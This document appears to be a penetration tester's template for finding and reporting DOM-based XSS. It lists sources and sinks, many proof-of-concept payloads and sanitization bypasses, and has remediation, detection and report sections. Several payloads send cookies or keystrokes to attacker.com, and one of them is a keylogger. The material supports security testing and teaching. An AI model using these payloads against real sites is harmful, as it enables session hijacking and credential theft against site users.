# DOM-Based XSS PoC Template

## Vulnerability Overview

**Vulnerability Type:** DOM-Based Cross-Site Scripting  
**Severity:** High  
**CVSS 3.1 Score:** 7.4 (High)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N  
**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)  

## Description

DOM-based XSS occurs when JavaScript code processes user-controllable data in an unsafe manner, writing it to dangerous sinks without proper validation. Unlike reflected/stored XSS, the payload never reaches the server - it's executed entirely in the client-side JavaScript.

## Vulnerability Discovery

**Affected Endpoint:**
```
https://target.com/dashboard#user=INJECTION_POINT
```

**Source (User Input):** `window.location.hash`  
**Sink (Dangerous Operation):** `document.write()` / `innerHTML` / `eval()`  
**Vulnerable Code:**
```javascript
var user = window.location.hash.substring(1);
document.getElementById('welcome').innerHTML = 'Welcome ' + user;
```

## Common Sources and Sinks

### Sources (User-Controllable Data)
```javascript
// URL-based sources
window.location.href
window.location.hash
window.location.search
document.URL
document.documentURI
document.baseURI

// Other sources
document.referrer
window.name
postMessage data
localStorage/sessionStorage
document.cookie
```

### Dangerous Sinks
```javascript
// HTML injection
element.innerHTML
element.outerHTML
document.write()
document.writeln()

// JavaScript execution
eval()
setTimeout(string)
setInterval(string)
Function(string)
execScript()

// DOM manipulation
element.insertAdjacentHTML()
element.setAttribute('onclick', ...)

// Navigation
location.href
location.assign()
location.replace()
```

## Proof of Concept

### Basic Payload (URL Hash)

```html
https://target.com/dashboard#<img src=x onerror=alert(document.domain)>
```

**Vulnerable Code:**
```javascript
document.getElementById('content').innerHTML = location.hash.slice(1);
```

### URL Search Parameter Exploitation

```html
https://target.com/page?name=<script>alert(1)</script>
```

**Vulnerable Code:**
```javascript
var params = new URLSearchParams(location.search);
document.write('Hello ' + params.get('name'));
```

### document.referrer Exploitation

```html
<!-- Attacker's page -->
<iframe src="https://target.com/dashboard"></iframe>
```

```html
<!-- On attacker's domain, set document.referrer -->
https://evil.com/<script>alert(1)</script>
```

**Vulnerable Code:**
```javascript
var ref = document.referrer;
document.getElementById('ref').innerHTML = ref;
```

### postMessage Exploitation

```javascript
// Attacker page
window.frames[0].postMessage('<img src=x onerror=alert(1)>', '*');
```

**Vulnerable Code:**
```javascript
window.addEventListener('message', function(e) {
  document.getElementById('msg').innerHTML = e.data;
});
```

## Advanced Exploitation Techniques

### 1. jQuery .html() Sink

```html
https://target.com/page#name=<img src=x onerror=alert(document.domain)>
```

**Vulnerable Code:**
```javascript
$('#welcome').html('Welcome ' + location.hash.slice(1));
```

### 2. AngularJS Template Injection

```html
https://target.com/page#{{constructor.constructor('alert(1)')()}}
```

**Vulnerable Code:**
```html
<div ng-app>
  <div ng-bind-html="userInput"></div>
</div>
```

### 3. eval() Sink Exploitation

```html
https://target.com/calc#expression=alert(document.domain)
```

**Vulnerable Code:**
```javascript
var expr = location.hash.slice(1);
var result = eval(expr);
```

### 4. setTimeout/setInterval String Execution

```html
https://target.com/page#delay=alert(1)
```

**Vulnerable Code:**
```javascript
var delay = location.hash.slice(1);
setTimeout(delay, 1000);
```

### 5. Cookie Theft via DOM XSS

```html
https://target.com/dashboard#name=<img src=x onerror="fetch('https://attacker.com/steal?c='+document.cookie)">
```

### 6. Prototype Pollution Leading to DOM XSS

```javascript
// Pollution
https://target.com/?__proto__[innerHTML]=<img src=x onerror=alert(1)>

// Trigger
var obj = {};
document.getElementById('test').innerHTML = obj.innerHTML; // XSS fires
```

## Step-by-Step Exploitation

### Phase 1: Source Identification

1. **Identify User-Controllable Sources**
   ```javascript
   // Check browser console
   console.log(location.href);
   console.log(location.hash);
   console.log(location.search);
   console.log(document.referrer);
   ```

2. **Trace Data Flow**
   - Open DevTools → Sources
   - Search for source usage (e.g., `location.hash`)
   - Set breakpoints to trace execution

### Phase 2: Sink Discovery

3. **Find Dangerous Sinks**
   ```javascript
   // Search for dangerous functions in source code
   document.write
   innerHTML
   eval
   setTimeout
   Function
   ```

4. **Map Source to Sink**
   ```javascript
   // Example flow
   var input = location.hash.slice(1);  // Source
   $('#content').html(input);           // Sink
   ```

### Phase 3: Exploitation

5. **Test Basic Payload**
   ```html
   https://target.com/page#<img src=x onerror=alert(1)>
   ```

6. **Bypass Sanitization**
   ```javascript
   // If simple payloads are sanitized, try:
   
   // URL encoding
   #%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
   
   // Double encoding
   #%253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E
   
   // Unicode escaping
   #\u003cimg src=x onerror=alert(1)\u003e
   
   // HTML entities
   #&lt;img src=x onerror=alert(1)&gt;
   ```

7. **Craft Final Exploit**
   ```javascript
   // Session theft
   #<img src=x onerror="new Image().src='https://attacker.com/log?cookie='+document.cookie">
   
   // Keylogger
   #<img src=x onerror="document.onkeypress=e=>fetch('https://attacker.com/key?k='+e.key)">
   ```

## Real-World Examples

### Example 1: jQuery Mobile DOM XSS

```javascript
// Vulnerable code in jQuery Mobile
var url = location.hash.replace(/^#/, "");
$("div").html("<h1>" + url + "</h1>");
```

**Exploit:**
```html
https://target.com/#<img src=x onerror=alert(document.domain)>
```

### Example 2: Google Maps Widget

```javascript
// Vulnerable widget implementation
var address = decodeURIComponent(location.hash.slice(1));
document.getElementById('map-label').innerHTML = address;
```

**Exploit:**
```html
https://target.com/map#%3Cscript%3Ealert(document.domain)%3C/script%3E
```

### Example 3: Single Page Application (SPA)

```javascript
// React/Vue-like routing
function route() {
  var page = location.hash.slice(1);
  document.getElementById('app').innerHTML = page;
}
window.onhashchange = route;
```

**Exploit:**
```html
https://target.com/#<img src=x onerror=alert(1)>
```

## Impact Assessment

**Confidentiality:** High - Session tokens and sensitive data can be stolen  
**Integrity:** Medium - Page content can be modified  
**Availability:** Low - Generally doesn't affect availability

**Attack Scenarios:**
- Session hijacking via cookie theft
- Credential harvesting through injected forms
- Redirection to phishing sites
- Keylogging and data exfiltration
- Account takeover

## Remediation

### Secure Coding Practices

1. **Avoid Dangerous Sinks**
   ```javascript
   // DON'T
   element.innerHTML = userInput;
   
   // DO
   element.textContent = userInput;
   ```

2. **Use Safe APIs**
   ```javascript
   // DON'T
   document.write(userInput);
   
   // DO
   var textNode = document.createTextNode(userInput);
   element.appendChild(textNode);
   ```

3. **Sanitize Before Dangerous Sinks**
   ```javascript
   // Use DOMPurify
   import DOMPurify from 'dompurify';
   
   var clean = DOMPurify.sanitize(userInput);
   element.innerHTML = clean;
   ```

4. **Validate URLs**
   ```javascript
   function isSafeUrl(url) {
     try {
       var parsed = new URL(url, location.origin);
       return parsed.protocol === 'https:' || parsed.protocol === 'http:';
     } catch {
       return false;
     }
   }
   
   var userUrl = location.hash.slice(1);
   if (isSafeUrl(userUrl)) {
     location.href = userUrl;
   }
   ```

5. **Content Security Policy**
   ```html
   <meta http-equiv="Content-Security-Policy" 
         content="default-src 'self'; script-src 'self' 'nonce-random123'">
   ```

### Framework-Specific Solutions

#### React
```javascript
// Safe by default
<div>{userInput}</div>  // Auto-escaped

// Dangerous (avoid)
<div dangerouslySetInnerHTML={{__html: userInput}} />
```

#### Vue
```vue
<!-- Safe -->
<div>{{ userInput }}</div>

<!-- Dangerous -->
<div v-html="userInput"></div>
```

#### Angular
```html
<!-- Safe -->
<div>{{ userInput }}</div>

<!-- Dangerous -->
<div [innerHTML]="userInput"></div>
```

## Testing Tools

```bash
# DOM XSS Scanner - Dominator
python3 domxsscanner.py -u "https://target.com/page#test"

# Burp Suite DOM Invader
# Enable DOM Invader extension in Burp

# Manual testing with browser DevTools
# 1. Open Console
# 2. Search for sources: location.hash, location.search
# 3. Set breakpoints on dangerous sinks
# 4. Test payloads

# Automated scanning with nuclei
nuclei -u https://target.com -t dom-xss-templates/
```

## Detection Script

```javascript
// Browser extension for DOM XSS detection
(function() {
  // Monitor dangerous sinks
  var originalInnerHTML = Object.getOwnPropertyDescriptor(Element.prototype, 'innerHTML');
  
  Object.defineProperty(Element.prototype, 'innerHTML', {
    set: function(value) {
      console.warn('[DOM XSS Detection] innerHTML set:', value);
      if (/<script|javascript:|onerror=|onload=/i.test(value)) {
        console.error('[ALERT] Potential DOM XSS detected!');
        console.trace();
      }
      return originalInnerHTML.set.call(this, value);
    }
  });
  
  // Monitor eval
  var originalEval = window.eval;
  window.eval = function(code) {
    console.warn('[DOM XSS Detection] eval called:', code);
    return originalEval(code);
  };
})();
```

## References

- **OWASP DOM XSS:** https://owasp.org/www-community/attacks/DOM_Based_XSS
- **PortSwigger DOM XSS:** https://portswigger.net/web-security/cross-site-scripting/dom-based
- **DOMPurify:** https://github.com/cure53/DOMPurify
- **DOM XSS Wiki:** https://github.com/wisec/domxsswiki

## Report Template

```markdown
**Title:** DOM-Based XSS in [Feature] via [Source]

**Severity:** High (CVSS 7.4)

**Description:**
The application processes user input from [source] and writes it to 
[sink] without proper validation, allowing arbitrary JavaScript execution.

**Vulnerable Code:**
```javascript
var input = location.hash.slice(1);
document.getElementById('content').innerHTML = input;
```

**Steps to Reproduce:**
1. Navigate to: https://target.com/page
2. Append to URL: #<img src=x onerror=alert(document.domain)>
3. Observe JavaScript execution

**Impact:**
- Session hijacking
- Cookie theft  
- Credential harvesting

**Proof of Concept:**
https://target.com/page#<img src=x onerror=fetch('https://attacker.com?c='+document.cookie)>

**Remediation:**
Replace innerHTML with textContent or use DOMPurify for sanitization
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
